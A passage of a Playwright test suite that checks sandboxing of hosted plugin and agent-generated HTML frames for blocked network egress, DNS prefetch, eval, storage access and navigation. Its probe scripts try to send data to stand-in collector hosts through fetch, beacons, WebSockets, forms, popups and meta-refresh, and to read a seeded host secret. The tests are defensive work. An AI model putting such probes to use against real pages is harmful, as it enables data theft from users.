            await page.evaluate(async source => { await new Function(`return (async () => {${source}})()`)(); }, probe('control.frame-egress.example.com', true));
            expect(packets).toBeGreaterThan(0);
            // Artifact HTML from agents or other people keeps the egress ceiling;
            // trusted plugin UI (owner ruling 2026-10-29) keeps its normal network.
            for (const kind of ['hosted', 'plugin']) {
                packets = 0;
                const dnsHost = kind + '.frame-egress.example.com';
                const bundle = artifactHtmlBundleFromBodyV1('<link rel="dns-prefetch" href="https://static.' + dnsHost + '/"><p>Guest</p><script type="module" src="probe.js"></script>');
                bundle.files['probe.js'] = file('text/javascript', probe(dnsHost, kind === 'plugin'));
                await page.evaluate(({ bundle, options }) => (window as unknown as HarnessWindow).hostedFrameHarness.mountBundle(bundle, options), {
                    bundle, options: kind === 'plugin' ? { ...generatedOptions, pluginAuthored: true } : { networkOff: true },
                });
                await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('load'));
                const frame = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame())!;
                await frame.waitForFunction(() => (window as unknown as GeneratedProbeWindow).generatedProbe !== undefined);
                const result = await frame.evaluate(() => (window as unknown as GeneratedProbeWindow).generatedProbe);
                counts.push(packets);
                if (kind === 'plugin') {
                    // Owner positive: native RTC and link hints stay usable.
                    expect(result).toMatchObject({ rtc: 'gathered' });
                    if (!result.denied || typeof result.denied !== 'object') throw new Error('Missing DNS mutation outcomes');
                    expect(Object.values(result.denied).some(Boolean)).toBe(false);
                    continue;
                }
                expect(result).toMatchObject({ ordinary: true, nestedFrames: 0, restore: [
                    { available: false, configurable: false, writable: false, deleted: false, redefined: false, assigned: false },
                    { available: false, configurable: false, writable: false, deleted: false, redefined: false, assigned: false },
                    { available: false, configurable: false, writable: false, deleted: false, redefined: false, assigned: false },
                ] });
                expect(result.dnsRestore).toEqual(Array.from({ length: 8 }, () => ({ deleted: false, redefined: false })));
                if (!result.denied || typeof result.denied !== 'object') throw new Error('Missing DNS mutation outcomes');
                expect(Object.entries(result.denied).filter(([name]) => name !== 'coercion').every(([, denied]) => denied)).toBe(true);
            }
            console.info('Frame ICE packets [hosted, plugin]:', counts);
        } finally {
            await browser.close();
            await new Promise<void>(resolve => stun.close(() => resolve()));
            // Chromium's own netlog is the DNS observer; it sees speculative
            // resolver requests even though no HTTP request follows them.
            const log = JSON.parse(await readFile(netLog, 'utf8')) as {
                constants: { logEventTypes: { HOST_RESOLVER_MANAGER_REQUEST: number } };
                events: { type: number; params?: { host?: string } }[];
            };
            dnsCounts = ['control', 'hosted', 'plugin'].map(name => log.events.filter(event =>
                event.type === log.constants.logEventTypes.HOST_RESOLVER_MANAGER_REQUEST
                && event.params?.host?.includes(`${name}.frame-egress.example.com`),
            ).length);
            console.info('Frame DNS resolver requests [control, hosted, plugin]:', dnsCounts);
            await rm(scratch, { recursive: true, force: true });
        }
        expect(counts[0]).toBe(0);
        expect(counts[1]).toBeGreaterThan(0);
        expect(dnsCounts[0]).toBeGreaterThan(0);
        expect(dnsCounts[1]).toBe(0);
        expect(dnsCounts[2]).toBeGreaterThan(0);
    });

    it.each([true, false])('enforces generated markup, literal-eval and remote-script scope (generated=$0)', async generated => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        let readDiagnostics = () => '';
        try {
            const context = await browser.newContext();
            const outbound: string[] = [];
            // Context routing includes requests initiated by nested opaque frames.
            await context.route(`${deniedOrigin}/**`, async route => {
                outbound.push(new URL(route.request().url()).pathname);
                await route.fulfill({ contentType: 'text/javascript', headers: { 'Access-Control-Allow-Origin': '*' }, body: 'export const value=1;' });
            });
            const page = await context.newPage();
            readDiagnostics = collectBrowserDiagnostics({ page });
            await page.goto(origin);
            await page.evaluate(() => {
                localStorage.setItem('host-secret', 'private-host-value');
                document.cookie = 'host-secret=private-host-value; path=/';
            });
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(({ bundle, options }) => (window as unknown as HarnessWindow).hostedFrameHarness.mountBundle(bundle, options), {
                bundle: generatedProbeBundle(),
                options: generated ? generatedOptions : { requestedCapabilities: { networkOrigins: [deniedOrigin] } },
            });
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('load'));
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame());
            expect(guest).toBeDefined();
            await guest!.waitForFunction(() => (window as unknown as GeneratedProbeWindow).generatedProbe !== undefined);
            const result = await guest!.evaluate(() => (window as unknown as GeneratedProbeWindow).generatedProbe);
            expect(result).toMatchObject({
                origin: 'null', value: 84, localRead: 42, color: 'rgb(123, 45, 67)',
                hostStorage: 'SecurityError', hostCookies: 'SecurityError', ownStorage: 'SecurityError', ownCookies: 'SecurityError',
                literalEval: 'EvalError', newFunction: 'EvalError', runtimeModule: 7, runtimeInline: true,
                markupInline: !generated, markupData: !generated, markupHandler: !generated,
            });
            expect(await page.evaluate(() => ({ storage: localStorage.getItem('host-secret'), cookies: document.cookie }))).toEqual({
                storage: 'private-host-value', cookies: 'host-secret=private-host-value',
            });
            if (generated) {
                expect(result).toMatchObject({
                    markupSvg: false, jsonInjected: false, htmlInjected: false, cssInjected: false, plainInjected: false,
                    classicRemote: 'blocked', dynamicRemote: 'TypeError', staticRemote: 'TypeError', mappedRemote: 'TypeError',
                });
                expect(outbound).toEqual([]);
            } else {
                // Sensitivity control through the same producer and frame: the caller
                // profile admits these sources, so a broken probe cannot pass silently.
                expect(result).toMatchObject({ classicRemote: 'ALLOWED', dynamicRemote: 'ALLOWED', staticRemote: 'ALLOWED', mappedRemote: 'ALLOWED' });
                expect(outbound.sort()).toEqual(['/classic.js', '/dynamic.js', '/mapped.js', '/static.js']);
            }
        } catch (error) {
            throw appendBrowserDiagnostics(error, `Generated document enforcement (generated=${generated})\n${readDiagnostics()}`);
        } finally { await browser.close(); }
    });

    it('denies generated connect, resource and popup egress before a network request', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        let readDiagnostics = () => '';
        try {
            const context = await browser.newContext();
            const outbound: string[] = [];
            await context.route(`${deniedOrigin}/**`, async route => {
                outbound.push(route.request().url());
                await route.fulfill({ contentType: 'text/plain', headers: { 'Access-Control-Allow-Origin': '*' }, body: 'unexpected egress' });
            });
            const sockets: string[] = [];
            const page = await context.newPage();
            // Passive observation preserves Chromium's own WebSocket constructor/CSP.
            page.on('websocket', socket => { if (socket.url().startsWith('wss://collector.example.test/')) sockets.push(socket.url()); });
            readDiagnostics = collectBrowserDiagnostics({ page });
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            const bundle = artifactHtmlBundleFromBodyV1('<p id="target">Guest</p><script type="module" src="probe.js"></script>');
            bundle.files['probe.js'] = file('text/javascript', `
                globalThis.violations = [];
                addEventListener('securitypolicyviolation', event => violations.push(event.effectiveDirective + ':' + event.blockedURI));
                const observed = {};
                try { await fetch('${deniedOrigin}/fetch'); observed.fetch='ALLOWED'; } catch (error) { observed.fetch=error.name; }
                observed.xhr = await new Promise(resolve => {
                    const xhr = new XMLHttpRequest(); xhr.onload=() => resolve('ALLOWED'); xhr.onerror=() => resolve('blocked');
                    xhr.open('GET','${deniedOrigin}/xhr'); xhr.send();
                });
                try { navigator.sendBeacon('${deniedOrigin}/beacon', 'synthetic'); } catch (error) { observed.beacon=error.name; }
                try { const socket = new WebSocket('wss://collector.example.test/socket'); socket.onerror = () => socket.close(); }
                catch (error) { observed.socket=error.name; }
                try { const events = new EventSource('${deniedOrigin}/events'); events.onerror = () => events.close(); }
                catch (error) { observed.events=error.name; }
                const image = new Image(); image.src='${deniedOrigin}/image'; document.body.append(image);
                document.getElementById('target').style.backgroundImage='url(${deniedOrigin}/background)';
                for (const [rel,path] of [['prefetch','prefetch'],['stylesheet','stylesheet']]) {
                    const link=document.createElement('link'); link.rel=rel; link.href='${deniedOrigin}/'+path; document.head.append(link);
                }
                observed.popup = window.open('${deniedOrigin}/popup') === null;
                try { document.createElement('iframe'); observed.nestedFrame='ALLOWED'; } catch (error) { observed.nestedFrame=error.name; }
                observed.worker = await new Promise(resolve => {
                    try { const worker=new Worker('data:text/javascript,postMessage(1)');
                        worker.onmessage=() => {worker.terminate();resolve('ALLOWED')};
                        worker.onerror=event => {event.preventDefault();worker.terminate();resolve('blocked')};
                    } catch (error) {resolve(error.name)}
                });
                globalThis.generatedProbe=observed;
            `);
            await page.evaluate(({ bundle, options }) => (window as unknown as HarnessWindow).hostedFrameHarness.mountBundle(bundle, options), { bundle, options: generatedOptions });
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('load'));
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame())!;
            await guest.waitForFunction(() => {
                const probe = window as unknown as GeneratedProbeWindow;
                return probe.generatedProbe !== undefined && ['fetch','xhr','beacon','socket','events','image','background','prefetch','stylesheet'].every(
                    path => probe.violations.some(uri => uri.endsWith('/' + path)),
                );
            });
            expect(await guest.evaluate(() => (window as unknown as GeneratedProbeWindow).generatedProbe)).toMatchObject({
                fetch: 'TypeError', xhr: 'blocked', popup: true, nestedFrame: 'SecurityError',
            });
            expect(['SecurityError', 'blocked']).toContain(await guest.evaluate(() => (window as unknown as GeneratedProbeWindow).generatedProbe.worker));
            expect(await guest.evaluate(() => (window as unknown as GeneratedProbeWindow).violations)).toContain('connect-src:wss://collector.example.test/socket');
            expect({ outbound, sockets }).toEqual({ outbound: [], sockets: [] });
        } catch (error) {
            throw appendBrowserDiagnostics(error, `Generated non-script egress\n${readDiagnostics()}`);
        } finally { await browser.close(); }
    });

    it('keeps an open-network question page local, including image, form, link and popup', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        let readDiagnostics = () => '';
        try {
            const context = await browser.newContext();
            const outbound: string[] = [];
            await context.route(`${deniedOrigin}/**`, async route => {
                outbound.push(new URL(route.request().url()).pathname);
                await route.fulfill({ contentType: 'text/plain', body: 'external' });
            });
            const page = await context.newPage();
            readDiagnostics = collectBrowserDiagnostics({ page });
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(({ url }) => (window as unknown as HarnessWindow).hostedFrameHarness.mountQuestionPage(`
                <button id="check">Try network</button>
                <form action="${url}/form"><input name="draft" value="synthetic"></form>
                <a id="link" href="${url}/link?draft=synthetic">link</a>
                <script>
                    document.querySelector('#check').onclick = async () => {
                        const observed = [];
                        try { await fetch('${url}/fetch?draft=synthetic'); observed.push('fetch'); } catch {}
                        const image = new Image();
                        await new Promise(resolve => {
                            image.onload = image.onerror = resolve;
                            image.src = '${url}/image?draft=synthetic';
                        });
                        document.querySelector('form').requestSubmit();
                        if (open('${url}/popup?draft=synthetic')) observed.push('popup');
                        document.body.dataset.probe = JSON.stringify(observed);
                    };
                </script>`), { url: deniedOrigin });
            const shell = page.frameLocator('iframe[data-testid="question"]');
            const frame = shell.frameLocator('iframe');
            await frame.locator('#check').click();
            expect(await frame.locator('body[data-probe]').getAttribute('data-probe')).toBe('[]');

            // A blocked attempt can retire the guest. Observe the policy decision in its shell.
            await shell.locator('body').evaluate((body, blockedOrigin) => {
                body.ownerDocument.addEventListener('securitypolicyviolation', event => {
                    if (event.effectiveDirective === 'frame-src' && event.blockedURI.replace(/\/$/, '') === blockedOrigin) {
                        console.debug('question guest link blocked');
                    }
                });
            }, deniedOrigin);
            await Promise.all([
                page.waitForEvent('console', { predicate: message => message.text() === 'question guest link blocked' }),
                frame.locator('#link').click(),
            ]);
            expect(outbound).toEqual([]);
            expect(context.pages()).toHaveLength(1);
        } catch (error) {
            throw appendBrowserDiagnostics(error, `Question page egress\n${readDiagnostics()}`);
        } finally { await browser.close(); }
    });

    it('contains generated meta-refresh navigation in the actual engine shell', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        let readDiagnostics = () => '';
        try {
            const context = await browser.newContext();
            const outbound: string[] = [];
            await context.route(`${deniedOrigin}/**`, async route => {
                outbound.push(route.request().url());
                await route.fulfill({ contentType: 'text/html', body: '<p>Unexpected navigation</p>' });
            });
            const page = await context.newPage();
            readDiagnostics = collectBrowserDiagnostics({ page });
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            const bundle = artifactHtmlBundleFromBodyV1(`<form method="post" action="${deniedOrigin}/form"><input name="value" value="synthetic"></form><script src="navigation.js"></script>`);
            bundle.files['navigation.js'] = file('text/javascript', `
                document.querySelector('form').requestSubmit();
                addEventListener('message', event => {
                    if(event.data !== 'meta-refresh') return;
                    const meta=document.createElement('meta'); meta.httpEquiv='refresh';
                    meta.content='0;url=${deniedOrigin}/refresh'; document.head.append(meta);
                });
                globalThis.generatedProbe={ready:true};
            `);
            await page.evaluate(({ bundle, options }) => (window as unknown as HarnessWindow).hostedFrameHarness.mountBundle(bundle, options), { bundle, options: generatedOptions });
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('load'));
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame())!;
            await guest.waitForFunction(() => (window as unknown as GeneratedProbeWindow).generatedProbe?.ready === true);
            const shell = guest.parentFrame()!;
            await shell.evaluate(() => {
                document.body.dataset.navigation = 'waiting';
                addEventListener('securitypolicyviolation', event => {
                    // Chromium redacts cross-origin violation paths to the origin.
                    if (event.effectiveDirective === 'frame-src' && new URL(event.blockedURI).origin === 'https://collector.example.test') document.body.dataset.navigation='blocked';
                });
                document.querySelector('iframe')!.contentWindow!.postMessage('meta-refresh', '*');
            });
            await shell.waitForFunction(() => document.body.dataset.navigation === 'blocked');
            expect(outbound).toEqual([]);
            expect(readDiagnostics()).toContain('allow-forms');
        } catch (error) {
            throw appendBrowserDiagnostics(error, `Generated document navigation\n${readDiagnostics()}`);
        } finally { await browser.close(); }
    });

    it('bootstraps caller presentation through the mounted host adapter and contained frame', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            const diagnostics = collectBrowserDiagnostics({ page });
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(() => {
                const harness = (window as unknown as HarnessWindow).hostedFrameHarness;
                harness.setCallerTheme('light');
                harness.mountCaller('<button onclick="this.textContent = String(Number(this.textContent) + 1)">0</button><div style="height:736px">Caller presentation</div>');
            });
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.heights.some(height => height >= 736))
                .catch(async error => {
                    const frames = await Promise.all(page.frames().map(frame => frame.evaluate(() => ({
                        bootstrap: Reflect.has(window, '__HAPPIER_PLUGIN_UI_HOST_API_CLIENT_V1__'),
                        height: document.body?.scrollHeight,
                    }))));
                    throw appendBrowserDiagnostics(error, `${diagnostics()}\nCaller frames: ${JSON.stringify(frames)}`);
                });
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame());
            if (!guest) throw new Error('Caller guest did not mount inside its navigation shell');
            await guest.waitForFunction(() => document.documentElement.style.getPropertyValue('--happier-plugin-color-canvas') !== '');
            expect(await guest.evaluate(() => Reflect.has(window, '__HAPPIER_PLUGIN_UI_HOST_API_CLIENT_V1__'))).toBe(true);
            await guest.locator('button').click();
            const before = await guest.evaluate(() => ({
                canvas: document.documentElement.style.getPropertyValue('--happier-plugin-color-canvas'),
                timeOrigin: performance.timeOrigin,
                viewport: innerHeight,
                content: document.body.scrollHeight,
            }));
            expect(before.viewport).toBeGreaterThanOrEqual(before.content);
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.setCallerTheme('dark'));
            await guest.waitForFunction(canvas => document.documentElement.style.getPropertyValue('--happier-plugin-color-canvas') !== canvas, before.canvas);
            await page.setViewportSize({ width: 390, height: 844 });
            expect(await guest.evaluate(() => ({ timeOrigin: performance.timeOrigin, count: document.querySelector('button')?.textContent })))
                .toEqual({ timeOrigin: before.timeOrigin, count: '1' });
        } finally { await browser.close(); }
    });

    for (const { name, launch } of [
        { name: 'Chromium', launch: () => chromium.launch({ executablePath: resolveChromiumExecutable() }) },
        { name: 'WebKit', launch: () => webkit.launch() },
    ]) {
        it(`connects an unbundled page with Work and declaration refusals in ${name}`, async (context) => {
            if (name === 'WebKit' && !existsSync(webkit.executablePath())) return context.skip();
            const browser = await launch().catch(error => {
                if (name === 'WebKit' && /missing dependencies|error while loading shared libraries/iu.test(String(error))) return null;
                throw error;
            });
            if (!browser) return context.skip();
            try {
                const page = await browser.newPage();
                await page.goto(origin);
                await page.addScriptTag({ url: `${origin}/bundle.js` });
                const script = `<script type="module">
const api = await window.happier.connect(), out = document.querySelector('output');
const work = { hostRead: 'session.work.get', input: {} };
const read = async ref => JSON.parse(new TextDecoder().decode((await api.readResource(ref)).bytes));
const render = async () => { out.textContent = (await read(work)).rows[0].title; };
if (out.hasAttribute('data-work')) { await api.watchResource(work, e => { if (e.kind === 'invalidated') void render(); }); await render(); }
else { out.textContent = (await read({ pluginId: 'acme.preview', localId: 'status' })).resource + ' / ' + (await api.executeAction('session.messages.recent.get', {})).action; }
                </script>`;
                await page.evaluate(html => (window as unknown as HarnessWindow).hostedFrameHarness.mountCallerWork(html),
                    `<output data-work></output><script>const happier = 'Author owned'; document.body.dataset.own = happier;</script>${script}`);
                const guest = page.frameLocator('[data-testid="work-caller"]').frameLocator('iframe');
                await guest.locator('output').waitFor({ state: 'attached' });
                expect(await guest.locator('output').evaluate(() => Reflect.has(window, 'happier'))).toBe(true);
                const connectionMarker = 'happier.pluginUi.hostApiCorrelationSequence.v1';
                expect(await guest.locator('output').evaluate((_element, marker) =>
                    Array.from(document.scripts).some(script => script.textContent?.includes(marker)), connectionMarker)).toBe(true);
                expect(await guest.locator('body').getAttribute('data-own')).toBe('Author owned');
                expect(await guest.locator('output').evaluate(() => {
                    const descriptor = Object.getOwnPropertyDescriptor(window, 'happier')!;
                    const api = descriptor.value;
                    return { keys: Object.keys(api), same: api.connect() === api.connect(),
                        writable: descriptor.writable, configurable: descriptor.configurable };
                })).toEqual({ keys: ['connect'], same: true, writable: true, configurable: true });
                await expect.poll(() => guest.locator('output').textContent()).toBe('Preparing report');
                await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.updateCallerWork('Report ready'));
                await expect.poll(() => guest.locator('output').textContent()).toBe('Report ready');

                await page.evaluate(html => (window as unknown as HarnessWindow).hostedFrameHarness.mountConnectCaller(html), `<output></output>${script}`);
                const ordinary = page.frameLocator('[data-testid="connect-caller"]').frameLocator('iframe');
                await expect.poll(() => ordinary.locator('output').textContent()).toBe('Read declared Resource / Ran declared Action');
                const refusals = await ordinary.locator('output').evaluate(async () => {
                    const api = await Reflect.get(window, 'happier').connect();
                    const outcomes = await Promise.allSettled([
                        api.readResource({ pluginId: 'acme.preview', localId: 'undeclared' }),
                        api.executeAction('session.retention.summary.get', {}),
                    ]);
                    return outcomes.map(result => result.status === 'rejected'
                        ? { code: result.reason.code, diagnostics: result.reason.diagnostics?.map((diagnostic: { code: string }) => diagnostic.code) } : result.status);
                });
                expect(refusals).toEqual([
                    { code: 'denied', diagnostics: ['caller_capability_not_admitted'] },
                    { code: 'denied', diagnostics: ['caller_capability_not_admitted'] },
                ]);

                await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.mountCaller('<p>Empty declaration</p>'));
                const empty = page.frameLocator('[data-testid="caller"]').frameLocator('iframe').getByText('Empty declaration');
                expect(await empty.evaluate((_element, marker) => ({
                    hasName: Reflect.has(window, 'happier'),
                    hasClient: Array.from(document.scripts).some(script => script.textContent?.includes(marker)),
                }), connectionMarker)).toEqual({ hasName: false, hasClient: false });
            } finally { await browser.close(); }
        });
    }

    it('keeps the Work guest focused and scrolled on live updates and opens a row only after a real press', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            const body = await buildCallerWorkGuest();
            await page.evaluate(html => (window as unknown as HarnessWindow).hostedFrameHarness.mountCallerWork(html), body);
            const surface = page.getByTestId('work-caller');
            const unavailable = page.getByTestId('work-caller-unavailable');
            await surface.or(unavailable).waitFor({ state: 'attached' });
            expect(await unavailable.count(), 'The caller Session Work declaration should mount a guest').toBe(0);
            const row = page.frameLocator('[data-testid="work-caller"]').frameLocator('iframe').getByRole('button', { name: 'Open Work row' });
            await row.waitFor();
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame());
            if (!guest) throw new Error('Work guest did not mount inside its navigation shell');
            const openedRows = () => page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.openedWorkRows);
            await expect.poll(() => guest.locator('#open-result').textContent()).toBe('denied');
            expect(await openedRows()).toEqual([]);
            expect(await guest.locator('#work-title').textContent()).toBe('Preparing report');
            // The independently bundled SDK and the App-supplied client use the same live document.
            expect(await guest.evaluate(async () => {
                const api = await Reflect.get(window, 'happier').connect();
                const work = await api.readResource({ hostRead: 'session.work.get', input: {} });
                return JSON.parse(new TextDecoder().decode(work.bytes)).rows[0].title;
            })).toBe('Preparing report');

            const draft = guest.getByRole('textbox', { name: 'Draft' });
            await draft.fill('unfinished draft');
            await draft.evaluate((input: HTMLInputElement) => input.setSelectionRange(2, 8));
            await guest.locator('#scroll-area').evaluate(element => { element.scrollTop = 73; });
            const before = await readWorkGuestPosition(guest);
            expect(before).toMatchObject({ focused: true, draft: 'unfinished draft', start: 2, end: 8, scrollTop: 73 });
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.updateCallerWork('Report ready'));
            await expect.poll(() => guest.locator('#work-title').textContent()).toBe('Report ready');
            expect(await readWorkGuestPosition(guest)).toEqual(before);

            await row.click();
            await expect.poll(() => guest.locator('#open-result').textContent()).toBe('opened');
            expect(await openedRows()).toEqual([{ kind: 'session', sessionId: 'browser-work-report' }]);

            await page.getByRole('button', { name: 'Park Work' }).click();
            await page.getByRole('button', { name: 'App control' }).click();
            await expect.poll(() => guest.locator('#open-result').textContent()).toMatch(/^(denied|unavailable)$/);
            expect(await openedRows()).toEqual([{ kind: 'session', sessionId: 'browser-work-report' }]);
        } finally { await browser.close(); }
    });

    it('draws a hosted page in the Inter the host supplies, in every language Inter covers', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(() => {
                const harness = (window as unknown as HarnessWindow).hostedFrameHarness;
                harness.setCallerTheme('light');
                harness.mountCaller('<style>span{font:600 40px var(--happier-plugin-text-body-family,monospace),monospace}</style>'
                    + '<span id="latin">Will it</span><br><span id="polish">Łódź śćż</span><br><span id="cyrillic">Привет</span>');
            });
            // The guest is an opaque origin, so only the driver can see its frame.
            const findGuest = () => page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame());
            await expect.poll(() => findGuest() !== undefined, { timeout: 30_000 }).toBe(true);
            const guest = findGuest()!;
            await guest.locator('#cyrillic').waitFor();
            const drawn = await guest.evaluate(async () => {
                await Promise.all([...document.querySelectorAll<HTMLLinkElement>('link[rel=stylesheet]')]
                    .map(link => link.sheet ?? new Promise(resolve => { link.onload = resolve; })));
                await document.fonts.load('600 40px Inter-Regular');
                return {
                    loaded: [...document.fonts].filter(face => face.status === 'loaded').length,
                    // The page's own fallback is monospace, so text Inter does not draw keeps the monospace width.
                    monospace: [...document.querySelectorAll('span')].filter(span => {
                        const width = span.getBoundingClientRect().width;
                        span.style.fontFamily = 'monospace';
                        return span.getBoundingClientRect().width === width;
                    }).map(span => span.id),
                };
            });
            expect(drawn).toEqual({ loaded: 1, monospace: [] });
        } finally { await browser.close(); }
    });

    it('resizes the mounted Widget guest to the Board viewport without losing its document state', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            const source = artifactHtmlBundleFromBodyV1(
                '<button onclick="this.textContent = String(Number(this.textContent) + 1)">0</button>',
            );
            const resize = (height: number) => page.evaluate(({ source, height }) =>
                (window as unknown as HarnessWindow).hostedFrameHarness.mountWidget(source, height), { source, height });
            await resize(232);
            const button = page.frameLocator('[data-testid="widget-guest"]').frameLocator('iframe').getByRole('button');
            await button.waitFor({ state: 'attached' });
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame());
            if (!guest) throw new Error('Widget guest did not mount inside its navigation shell');
            await expect.poll(() => guest.evaluate(() => innerHeight)).toBe(232);
            await button.click();
            const timeOrigin = await guest.evaluate(() => performance.timeOrigin);
            await resize(160);
            await expect.poll(() => guest.evaluate(() => innerHeight)).toBe(160);
            expect(await guest.evaluate(() => ({
                timeOrigin: performance.timeOrigin,
                count: document.querySelector('button')?.textContent,
            }))).toEqual({ timeOrigin, count: '1' });
        } finally { await browser.close(); }
    });

    it('admits the generated SDK ready object across the trusted shell into the strict host bridge', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.mount('<p>SDK guest</p>', 'none', undefined, true));
            await page.waitForFunction(() => {
                const harness = (window as unknown as HarnessWindow).hostedFrameHarness;
                return harness.events.includes('ready') || harness.rejections.length > 0;
            });
            expect(await page.evaluate(() => ({
                ready: (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('ready'),
                rejections: (window as unknown as HarnessWindow).hostedFrameHarness.rejections,
            }))).toEqual({ ready: true, rejections: [] });
        } finally { await browser.close(); }
    });

    it('refuses non-JSON port payloads and mismatched identities through the opaque URL wrapper', async () => {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            const pageErrors: string[] = [];
            page.on('pageerror', error => pageErrors.push(error.message));
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.mount(`<script>
                const channel = new MessageChannel();
                const envelope = {version:1,identity:{instanceId:'browser-visual',mountNonce:'browser-nonce'},sequence:0,kind:'ready',payload:null};
                channel.port1.onmessage = event => {
                    if (event.data.requestSequence === 99) document.body.dataset.barrier = 'ack';
                };
                parent.postMessage(envelope, '*', [channel.port2]);
                const cycle = {}; cycle.self = cycle;
                for (const payload of [new Date(), new Map([['key','value']]), NaN, Infinity, [1,,3], cycle]) {
                    channel.port1.postMessage({...envelope, sequence:1, payload});
                }
                channel.port1.postMessage({...envelope, identity:{...envelope.identity,mountNonce:'wrong'}, payload:{ready:true}});
                channel.port1.postMessage({...envelope, kind:'heightChanged', payload:{height:100}});
                const unsupportedChannel = new MessageChannel();
                channel.port1.postMessage({...envelope, payload:{port:unsupportedChannel.port1}}, [unsupportedChannel.port1]);
                channel.port1.postMessage({...envelope, sequence:99, payload:{nested:[{ready:true}]}});
            </script>`, 'none'));
            await page.waitForFunction(() => (window as unknown as HarnessWindow).hostedFrameHarness.events.includes('ready'));
            const guest = page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame())!;
            await guest.waitForFunction(() => document.body.dataset.barrier === 'ack');
            expect(await page.evaluate(() => ({
                readyCount: (window as unknown as HarnessWindow).hostedFrameHarness.events.filter(kind => kind === 'ready').length,
                rejections: (window as unknown as HarnessWindow).hostedFrameHarness.rejections,
            }))).toEqual({
                readyCount: 2,
                rejections: [...Array<string>(6).fill('invalid_message'), 'identity_mismatch', 'message_kind_denied', 'invalid_message'],
            });
            expect(pageErrors).toEqual([]);
        } finally { await browser.close(); }
    });

    async function withMovablePage(run: (movable: Readonly<{
        guest: () => Frame | undefined;
        arrange: (next: Readonly<{ shown?: boolean; last?: boolean }>) => Promise<void>;
        frameWindowChangesOn: (act: () => Promise<void>) => Promise<boolean>;
        read: () => Promise<Readonly<{ typed: string; place: number; timeOrigin: number }> | null>;
        failed: () => Promise<boolean>;
    }>) => Promise<void>) {
        const browser = await chromium.launch({ executablePath: resolveChromiumExecutable() });
        try {
            const page = await browser.newPage();
            // The real network boundary; containment stays the browser's own.
            await page.context().route('https://collector.example.test/**', route => route.fulfill({ contentType: 'text/html', body: '<p>Elsewhere</p>' }));
            await page.goto(origin);
            await page.addScriptTag({ url: `${origin}/bundle.js` });
            await page.evaluate(() => (window as unknown as HarnessWindow).hostedFrameHarness.mountMovable(
                '<input><section id="letter" style="height:80px;overflow:auto"><div style="height:900px">Letter</div></section>'));
            const guest = () => page.frames().find(frame => frame.parentFrame()?.parentFrame() === page.mainFrame());
            const read = async () => await guest()?.evaluate(() => ({ typed: document.querySelector('input')!.value,
                place: document.querySelector('#letter')!.scrollTop, timeOrigin: performance.timeOrigin })).catch(() => null) ?? null;
            await expect.poll(read, { timeout: 15_000 }).not.toBeNull();
            await guest()!.locator('input').fill('19');
            await guest()!.evaluate(() => { document.querySelector('#letter')!.scrollTop = 240; });
            await run({ guest, read,
                arrange: next => page.evaluate(next => (window as unknown as HarnessWindow).hostedFrameHarness.arrangeMovable(next), next),
                frameWindowChangesOn: async act => {
                    await page.evaluate(() => Reflect.set(globalThis, 'frameWindow', document.querySelector<HTMLIFrameElement>('[data-testid="movable"]')!.contentWindow));
                    await act();
                    return page.evaluate(() => Reflect.get(globalThis, 'frameWindow') !== document.querySelector<HTMLIFrameElement>('[data-testid="movable"]')?.contentWindow);
                },
                failed: async () => await page.locator('[data-testid="movable-error"]').count() > 0,
            });
        } finally { await browser.close(); }
    }

    it('keeps the place and the typed value of a page whose tab was hidden', async () => {
